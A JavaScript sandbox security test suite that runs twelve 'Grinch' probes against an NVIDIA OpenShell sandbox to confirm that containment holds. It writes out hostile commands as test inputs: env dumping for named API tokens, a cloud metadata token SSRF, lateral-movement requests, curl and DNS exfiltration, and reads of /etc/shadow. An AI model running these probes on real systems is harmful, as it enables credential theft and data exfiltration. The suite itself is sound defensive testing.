// The Grinch Pen-Test Suite (12 Probes) — live proof that NVIDIA OpenShell allows
// real engineering work while blocking secret theft, placeholder replay, cloud metadata SSRF,
// lateral movement, internet/DNS exfiltration, binary impersonation, L7 path escapes,
// Landlock filesystem escapes, capability/privilege escalation, and .git/symlink poisoning.

import { execFile } from "node:child_process";
import { lstat } from "node:fs/promises";
import { join } from "node:path";
import { promisify } from "node:util";
import { evaluateDnsTwoSides } from "../src/dns-canary.mjs";

const exec = promisify(execFile);

async function defaultExec(command, args, timeoutMs = 20_000) {
  try {
    const { stdout, stderr } = await exec(command, args, {
      encoding: "utf8",
      timeout: timeoutMs,
      maxBuffer: 4 * 1024 * 1024,
      env: { ...process.env, PATH: `/snap/bin:${process.env.PATH || ""}` },
    });
    return { code: 0, stdout: stdout.trim(), stderr: stderr.trim() };
  } catch (error) {
    const stdout = String(error.stdout || "").trim();
    const stderr = String(error.stderr || "").trim();
    return {
      code: typeof error.code === "number" ? error.code : 1,
      stdout,
      stderr: stderr || (stdout ? "" : String(error.message || "").trim()),
    };
  }
}

export function buildOpenShellPrefix({ workspace = "workshop", gateway = "" }) {
  const args = [];
  if (gateway) args.push("--gateway", gateway);
  if (workspace) args.push("--workspace", workspace);
  return args;
}

export async function discoverSandboxName({
  openshellCommand = "openshell",
  workspace = "workshop",
  gateway = "",
  execFn = defaultExec,
}) {
  const prefix = buildOpenShellPrefix({ workspace, gateway });
  const res = await execFn(openshellCommand, [...prefix, "sandbox", "list", "--output", "json"]);
  if (res.code !== 0) {
    throw new Error(`Could not list OpenShell sandboxes: ${res.stderr || res.stdout}`);
  }
  const parsed = JSON.parse(res.stdout);
  const sandboxes = Array.isArray(parsed) ? parsed : parsed?.sandboxes || [];
  const first = sandboxes.find(entry => entry && typeof entry.name === "string" && entry.name.trim());
  if (!first) {
    throw new Error(
      `No running OpenShell sandbox found in workspace "${workspace}". Trigger one OpenClaw turn or pass --sandbox=<name>.`,
    );
  }
  return first.name;
}

export function parseEnvMap(envText) {
  const map = new Map();
  for (const rawLine of String(envText || "").split("\n")) {
    const line = rawLine.trim();
    const eq = line.indexOf("=");
    if (eq > 0) map.set(line.slice(0, eq), line.slice(eq + 1));
  }
  return map;
}

export function evaluateSecretEnvOutput(envText) {
  const map = parseEnvMap(envText);
  const leaks = [];
  for (const forbidden of [
    "GITHUB_TOKEN",
    "GH_TOKEN",
    "REQUESTY_API_KEY",
    "OPENAI_API_KEY",
    "ANTHROPIC_API_KEY",
    "MATTERMOST_BOT_TOKEN",
    "SLACK_BOT_TOKEN",
    "SLACK_APP_TOKEN",
    "MSTEAMS_APP_PASSWORD",
    "OPENCLAW_GATEWAY_TOKEN",
    "WORKSHOP_UI_TOKEN",
  ]) {
    if (map.has(forbidden) && map.get(forbidden)) {
      leaks.push(`${forbidden} present in sandbox env`);
    }
  }
  const stagingToken = map.get("STAGING_API_TOKEN") || "";
  if (stagingToken && !stagingToken.startsWith("openshell:resolve:")) {
    leaks.push("STAGING_API_TOKEN holds a raw secret instead of an openshell:resolve: placeholder");
  }
  return {
    held: leaks.length === 0,
    placeholderObserved: stagingToken.startsWith("openshell:resolve:"),
    stagingPlaceholder: stagingToken.startsWith("openshell:resolve:") ? stagingToken : "",
    leaks,
  };
}

export function formatScorecard(report) {
  const lines = [
    "",
    "========================================================================",
    `  NORTH POLE SECURITY — FULL PEN-TEST SCORECARD (${report.probes.length} PROBES)`,
    "========================================================================",
    `  Sandbox:   ${report.sandboxName} (workspace: ${report.workspace})`,
    `  Timestamp: ${report.timestamp}`,
    "------------------------------------------------------------------------",
  ];

  for (const probe of report.probes) {
    const status = probe.held ? (probe.kind === "task" ? "[ALLOWED]" : "[BLOCKED]") : "[FAILED ]";
    lines.push(`  ${status} ${probe.id.padEnd(28)} ${probe.summary}`);
    if (probe.evidence) {
      lines.push(`            -> ${probe.evidence}`);
    }
  }

  lines.push("------------------------------------------------------------------------");
  lines.push(
    report.allControlsHeld
      ? `  VERDICT: ALL ${report.probes.length}/${report.probes.length} OPENSHELL SECURITY CONTROLS HELD (NICE LIST)`
      : "  VERDICT: ONE OR MORE CONTROLS FAILED — INSPECT BEFORE SHIPPING",
  );
  lines.push("========================================================================");
  lines.push("");
  return lines.join("\n");
}

function snippet(res, maxLen = 220) {
  const combined = [res.stderr, res.stdout].filter(Boolean).join(" | ").replace(/\s+/g, " ").trim();
  return combined.length > maxLen ? combined.slice(0, maxLen) + "..." : combined;
}

export async function runGrinchAudit({
  sandboxName = "",
  workspace = "workshop",
  gateway = "",
  openshellCommand = "openshell",
  homeDir = "",
  stagingPort = 4040,
  stagingLocalUrl = process.env.STAGING_LOCAL_URL || `http://127.0.0.1:${stagingPort}`,
  dnsCanaryZone = "",
  dnsCanaryToken = "gift-list-4417",
  dnsCanaryUrl = "",
  dnsCanary = null,
  jsonOutput = false,
  quiet = false,
  execFn = defaultExec,
  fetchFn = globalThis.fetch,
} = {}) {
  const targetSandbox =
    sandboxName || (await discoverSandboxName({ openshellCommand, workspace, gateway, execFn }));
  const prefix = buildOpenShellPrefix({ workspace, gateway });
  const sandboxExec = commandArgs =>
    execFn(openshellCommand, [...prefix, "sandbox", "exec", targetSandbox, "--", ...commandArgs]);

  const probes = [];

  // 1. Legitimate engineering work succeeds inside OpenShell
  const testCmd = "/usr/local/bin/node --test /sandbox/workspace/test/orders.test.mjs";
  const testRes = await sandboxExec(["/usr/local/bin/node", "--test", "/sandbox/workspace/test/orders.test.mjs"]);
  probes.push({
    id: "real-task-unit-tests",
    category: "Baseline Work",
    kind: "task",
    command: testCmd,
    summary: "Run North Pole Orders unit tests inside OpenShell",
    held: testRes.code === 0,
    evidence: testRes.code === 0 ? "node --test exited 0" : `exit=${testRes.code} ${snippet(testRes)}`,
    rawOutput: snippet(testRes, 400),
  });

  // 2. Secret scraping from sandbox env
  const envRes = await sandboxExec(["/usr/bin/env"]);
  const secretEval = evaluateSecretEnvOutput(envRes.stdout);
  const envHeld = envRes.code === 0 && secretEval.held;
  probes.push({
    id: "grinch-secret-scrape",
    category: "Credential Custody",
    kind: "attack",
    command: "/usr/bin/env",
    summary: "Dump env for GITHUB_TOKEN, REQUESTY_API_KEY, OPENAI_API_KEY, raw STAGING_API_TOKEN",
    held: envHeld,
    evidence: envRes.code !== 0
      ? `Failed to inspect sandbox env (exit=${envRes.code}): ${snippet(envRes, 160)}`
      : secretEval.held
        ? secretEval.placeholderObserved
          ? `Zero real keys; STAGING_API_TOKEN=${secretEval.stagingPlaceholder}`
          : "Zero real keys present in sandbox env"
        : secretEval.leaks.join("; "),
    rawOutput: envRes.code !== 0
      ? snippet(envRes, 300)
      : secretEval.held
        ? "0 forbidden keys detected"
        : secretEval.leaks.join("; "),
  });

  // 3. Stolen placeholder replay proof (replaying the captured placeholder outside OpenShell fails 403)
  const replayToken = secretEval.stagingPlaceholder || "openshell:resolve:env:STAGING_API_TOKEN";
  let replayHeld = false;
  let replayEvidence = "";
  let replayRaw = "";
  try {
    const replayRes = await fetchFn(`${stagingLocalUrl.replace(/\/+$/, "")}/v1/staging/verify`, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        Authorization: `Bearer ${replayToken}`,
      },
      body: JSON.stringify({ service: "grinch-replay", checks: { allPassed: true } }),
      signal: AbortSignal.timeout(5_000),
    });
    const replayText = await replayRes.text();
    replayHeld = replayRes.status === 403 && /placeholder/i.test(replayText);
    replayEvidence = replayHeld
      ? `Stolen placeholder rejected out-of-band (HTTP ${replayRes.status}: unsubstituted_openshell_placeholder)`
      : `UNEXPECTED replay response HTTP ${replayRes.status}: ${replayText.slice(0, 120)}`;
    replayRaw = `HTTP ${replayRes.status} ${replayText.slice(0, 260)}`;
  } catch (error) {
    replayHeld = false;
    replayEvidence = `Could not reach host staging API at ${stagingLocalUrl}: ${error.message}`;
    replayRaw = error.message;
  }
  probes.push({
    id: "grinch-placeholder-replay",
    category: "Credential Custody",
    kind: "attack",
    command: `POST ${stagingLocalUrl}/v1/staging/verify with stolen Bearer ${replayToken}`,
    summary: "Replay stolen STAGING_API_TOKEN placeholder directly outside OpenShell supervisor",
    held: replayHeld,
    evidence: replayEvidence,
    rawOutput: replayRaw,
  });

  // 4. Cloud metadata SSRF (replays June 13 GCE metadata attack using the allowed node binary!)
  const metaCode =
    'fetch("http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token",{headers:{"Metadata-Flavor":"Google"},signal:AbortSignal.timeout(4000)}).then(r=>process.exit(r.ok?0:1)).catch(e=>{console.error(e.message);process.exit(2)})';
  const metaRes = await sandboxExec(["/usr/local/bin/node", "-e", metaCode]);
  probes.push({
    id: "grinch-cloud-metadata-ssrf",
    category: "Network & SSRF",
    kind: "attack",
    command: "node -> http://169.254.169.254/computeMetadata/v1/...",
    summary: "Steal GCP cloud identity token from GCE metadata server (169.254.169.254)",
    held: metaRes.code !== 0,
    evidence:
      metaRes.code !== 0
        ? `Blocked by OpenShell default-deny egress + zero cloud IAM (exit=${metaRes.code})`
        : "UNEXPECTED: cloud metadata endpoint responded 200",
    rawOutput: snippet(metaRes, 300),
  });

  // 5. Lateral movement to the approver sign-in (:4084) & OpenClaw Gateway (:18789) via allowed node binary
  const lateralCode =
    'Promise.allSettled([fetch("http://host.openshell.internal:4084/",{signal:AbortSignal.timeout(4000)}),fetch("http://host.openshell.internal:18789/readyz",{signal:AbortSignal.timeout(4000)})]).then(rs=>{const reached=rs.filter(r=>r.status==="fulfilled"&&r.value.ok);if(reached.length){console.log("REACHED");process.exit(0);}console.error(rs.map(r=>r.status==="rejected"?r.reason.message:"HTTP "+r.value.status).join("; "));process.exit(2);})';
  const lateralRes = await sandboxExec(["/usr/local/bin/node", "-e", lateralCode]);
  probes.push({
    id: "grinch-lateral-movement",
    category: "Network & SSRF",
    kind: "attack",
    command: "node -> host.openshell.internal:4084 (approver sign-in) & :18789 (OpenClaw Gateway)",
    summary: "Pivot laterally from sandbox to the approver sign-in (:4084) or OpenClaw Gateway (:18789)",
    held: lateralRes.code !== 0,
    evidence:
      lateralRes.code !== 0
        ? `Blocked by OpenShell port pinning (only :${stagingPort} permitted, exit=${lateralRes.code})`
        : "UNEXPECTED: sandbox reached the approver sign-in or Gateway port",
    rawOutput: snippet(lateralRes, 300),
  });

  // 6. External internet exfiltration blocked by default-deny egress
  const exfilRes = await sandboxExec(["/usr/bin/curl", "-fsS", "--max-time", "5", "https://example.com"]);
  probes.push({
    id: "grinch-internet-exfil",
    category: "Network & SSRF",
    kind: "attack",
    command: "/usr/bin/curl -fsS --max-time 5 https://example.com",
    summary: "Exfiltrate source to external internet (curl https://example.com)",
    held: exfilRes.code !== 0,
    evidence:
      exfilRes.code !== 0
        ? `Blocked by default-deny egress (exit=${exfilRes.code})`
        : "UNEXPECTED: outbound internet succeeded",
    rawOutput: snippet(exfilRes, 300),
  });

  // 7. DNS exfiltration / arbitrary external resolution probe (with optional far-side canary proof)
  // An inside-only check (ENOTFOUND or RFC 2544 sinkhole 198.18.0.0/15) cannot prove by itself
  // that a forwarding resolver (e.g. Kubernetes CoreDNS) did not forward the subdomain secret
  // upstream before returning NXDOMAIN. When a far-side canary listener (`dnsCanary` or
  // `dnsCanaryUrl`) is supplied, Probe 7 verifies BOTH sides of the boundary and fails closed
  // on any silent downgrade.
  const hasFarSideCanary = Boolean(dnsCanary || dnsCanaryUrl);
  const cleanCanaryZone = String(dnsCanaryZone || "").trim().replace(/^\.+|\.+$/g, "");
  const cleanCanaryToken = String(dnsCanaryToken || "gift-list-4417").trim();
  const dnsQueryDomain = cleanCanaryZone
    ? `${cleanCanaryToken}.${cleanCanaryZone}`
    : hasFarSideCanary
      ? `${cleanCanaryToken}.leak.example`
      : "exfil-secret.example.com";

  if (dnsCanary?.reset) {
    dnsCanary.reset();
  } else if (dnsCanaryUrl) {
    await fetchFn(`${String(dnsCanaryUrl).replace(/\/+$/, "")}/reset`, {
      method: "POST",
      signal: AbortSignal.timeout(4_000),
    }).catch(() => {});
  }

  const dnsCode =
    `import("node:dns/promises").then(d=>d.resolve4(${JSON.stringify(dnsQueryDomain)})).then(ips=>{console.log(ips.join(","));process.exit(0)}).catch(e=>{console.error(e.code||e.message);process.exit(2)})`;
  const dnsRes = await sandboxExec(["/usr/local/bin/node", "-e", dnsCode]);
  const resolvedIps = dnsRes.code === 0
    ? dnsRes.stdout.split(",").map(s => s.trim()).filter(Boolean)
    : [];

  let farSideListenerVerified = false;
  let farSideObservedQueries = [];
  let farSideError = "";

  if (dnsCanary) {
    farSideListenerVerified = true;
    farSideObservedQueries = dnsCanary.getLeaks(cleanCanaryToken);
  } else if (dnsCanaryUrl) {
    try {
      const eventsUrl = `${String(dnsCanaryUrl).replace(/\/+$/, "")}/events?token=${encodeURIComponent(cleanCanaryToken)}`;
      const canaryRes = await fetchFn(eventsUrl, { signal: AbortSignal.timeout(5_000) });
      if (!canaryRes.ok) {
        farSideError = `Far-side DNS canary returned HTTP ${canaryRes.status}`;
      } else {
        const body = await canaryRes.json();
        farSideListenerVerified = true;
        farSideObservedQueries = Array.isArray(body?.leaks) ? body.leaks : [];
      }
    } catch (error) {
      farSideError = `Far-side DNS canary unreachable at ${dnsCanaryUrl}: ${error.message}`;
    }
  }

  const dnsEval = evaluateDnsTwoSides({
    queryDomain: dnsQueryDomain,
    insideOutcome: dnsRes.code !== 0 ? "blocked" : "resolved",
    resolvedIps,
    farSideListenerVerified,
    farSideObservedQueries,
  });

  const dnsHeld = hasFarSideCanary
    ? !farSideError && dnsEval.farSideVerdict === "PASS"
    : dnsEval.insideOnlyVerdict === "PASS";

  let dnsEvidence;
  if (farSideError) {
    dnsEvidence = `FAIL CLOSED: ${farSideError}`;
  } else if (hasFarSideCanary) {
    dnsEvidence = dnsEval.summary;
  } else if (dnsRes.code !== 0) {
    dnsEvidence = `Inside-only: sandbox DNS lookup blocked (exit=${dnsRes.code}; pass --dns-canary-url for far-side proof)`;
  } else if (dnsEval.insideOnlyVerdict === "PASS") {
    dnsEvidence = `Inside-only: intercepted by local DNS sinkhole (${resolvedIps.join(", ")}, RFC 2544; pass --dns-canary-url for far-side proof)`;
  } else {
    dnsEvidence = `UNEXPECTED: real external DNS resolved (${snippet(dnsRes, 80)})`;
  }

  probes.push({
    id: "grinch-dns-exfil",
    category: "Network & SSRF",
    kind: "attack",
    command: `node -> dns.resolve4(${JSON.stringify(dnsQueryDomain)})`,
    summary: "Exfiltrate encoded data via unapproved external DNS lookup",
    held: dnsHeld,
    farSideVerified: farSideListenerVerified && !farSideError,
    farSideQueryCount: dnsEval.farSideQueryCount,
    silentDowngradeCaught: dnsEval.silentDowngradeCaught,
    evidence: dnsEvidence,
    rawOutput: snippet(dnsRes, 300),
  });

  // 8. Binary impersonation (curl hitting the staging endpoint allowed ONLY for node)
  const impersonateRes = await sandboxExec([
    "/usr/bin/curl",
    "-fsS",
    "--max-time",
    "5",
    `http://host.openshell.internal:${stagingPort}/healthz`,
  ]);
  probes.push({
    id: "grinch-binary-impersonate",
    category: "Binary & L7 Policy",
    kind: "attack",
    command: `/usr/bin/curl -fsS http://host.openshell.internal:${stagingPort}/healthz`,
    summary: `Call allowed staging port :${stagingPort} via curl instead of /usr/local/bin/node`,
    held: impersonateRes.code !== 0,
    evidence:
      impersonateRes.code !== 0
        ? `Blocked by binary-scoped network policy (exit=${impersonateRes.code})`
        : "UNEXPECTED: curl reached node-only staging endpoint",
    rawOutput: snippet(impersonateRes, 300),
  });

  // 9. L7 HTTP path/method policy (even allowed /usr/local/bin/node cannot read /v1/staging/events)
  const l7Code = `fetch("http://host.openshell.internal:${stagingPort}/v1/staging/events",{signal:AbortSignal.timeout(5000)}).then(async r=>{console.error("HTTP "+r.status+" "+(await r.text()).slice(0,100));process.exit(r.ok?0:1)}).catch(e=>{console.error(e.message);process.exit(2)})`;
  const l7Res = await sandboxExec(["/usr/local/bin/node", "-e", l7Code]);
  probes.push({
    id: "grinch-l7-path-escape",
    category: "Binary & L7 Policy",
    kind: "attack",
    command: `node -> GET http://host.openshell.internal:${stagingPort}/v1/staging/events`,
    summary: "Read operator audit log GET /v1/staging/events via allowed /usr/local/bin/node",
    held: l7Res.code !== 0,
    evidence:
      l7Res.code !== 0
        ? `Blocked by OpenShell L7 HTTP path allowlist (exit=${l7Res.code})`
        : "UNEXPECTED: node reached disallowed /v1/staging/events endpoint",
    rawOutput: snippet(l7Res, 300),
  });

  // 10. Landlock filesystem escape (write to read-only /opt and read /etc/shadow)
  const fsRes = await sandboxExec([
    "/bin/sh",
    "-c",
    "echo pwn > /opt/grinch-pwn.txt 2>&1 || cat /etc/shadow 2>&1",
  ]);
  probes.push({
    id: "grinch-landlock-escape",
    category: "Kernel & Filesystem",
    kind: "attack",
    command: "echo pwn > /opt/grinch-pwn.txt || cat /etc/shadow",
    summary: "Write outside /sandbox (/opt) or read /etc/shadow",
    held: fsRes.code !== 0,
    evidence:
      fsRes.code !== 0
        ? `Blocked by Linux Landlock hard_requirement + non-root (exit=${fsRes.code})`
        : "UNEXPECTED: write to /opt or read of /etc/shadow succeeded",
    rawOutput: snippet(fsRes, 300),
  });

  // 11. Privilege escalation, Linux capabilities & seccomp mount check
  const privCmd =
    'uid=$(id -u); cap=$(awk \'/^CapEff:/{print $2}\' /proc/self/status 2>/dev/null || echo unknown); echo "uid=$uid capEff=$cap"; test "$uid" -ne 0 && test "$cap" = "0000000000000000" && ! mount -t tmpfs none /tmp 2>/dev/null';
  const privRes = await sandboxExec(["/bin/sh", "-c", privCmd]);
  probes.push({
    id: "grinch-priv-esc-caps",
    category: "Kernel & Filesystem",
    kind: "attack",
    command: "id -u + /proc/self/status CapEff + mount -t tmpfs",
    summary: "Verify non-root UID, zero Linux capabilities (CapEff=0), and mount syscall blocked",
    held: privRes.code === 0,
    evidence:
      privRes.code === 0
        ? `Confirmed unprivileged (${privRes.stdout.replace(/\s+/g, ", ")}); mount denied`
        : `UNEXPECTED privilege state: ${snippet(privRes, 180)}`,
    rawOutput: snippet(privRes, 300),
  });

  // 12. Host Git & symlink escape isolation (.git absent + symlink to /etc/shadow blocked)
  const gitSymCmd =
    'if [ -e /sandbox/workspace/.git ] || [ -L /sandbox/workspace/.git ]; then echo "GIT_FOUND"; exit 0; fi; ln -sf /etc/shadow /sandbox/workspace/.grinch-symlink-test 2>/dev/null; out=$(cat /sandbox/workspace/.grinch-symlink-test 2>&1); rc=$?; rm -f /sandbox/workspace/.grinch-symlink-test; echo "$out"; test $rc -eq 0';
  const gitRes = await sandboxExec(["/bin/sh", "-c", gitSymCmd]);
  let hostGitClean = true;
  if (homeDir) {
    try {
      await lstat(join(homeDir, "workspace", ".git"));
      hostGitClean = false;
    } catch (error) {
      hostGitClean = error.code === "ENOENT";
    }
  }
  probes.push({
    id: "grinch-git-symlink-isolation",
    category: "Git & Workspace Boundary",
    kind: "attack",
    command: "check /sandbox/workspace/.git + symlink /sandbox/workspace/.grinch-symlink-test -> /etc/shadow",
    summary: "Access .git/hooks or escape workspace via symlink to /etc/shadow",
    held: gitRes.code !== 0 && hostGitClean,
    evidence:
      gitRes.code !== 0 && hostGitClean
        ? ".git excluded from sandbox & host workspace; symlink read to /etc/shadow denied"
        : `UNEXPECTED: .git present or symlink escape succeeded (${snippet(gitRes, 120)})`,
    rawOutput: snippet(gitRes, 300),
  });

  const report = {
    sandboxName: targetSandbox,
    workspace,
    timestamp: new Date().toISOString(),
    allControlsHeld: probes.every(p => p.held),
    passedCount: probes.filter(p => p.held).length,
    totalCount: probes.length,
    probes,
  };

  if (!quiet) {
    if (jsonOutput) {
      console.log(JSON.stringify(report, null, 2));
    } else {
      console.log(formatScorecard(report));
    }
  }

  return report;
}
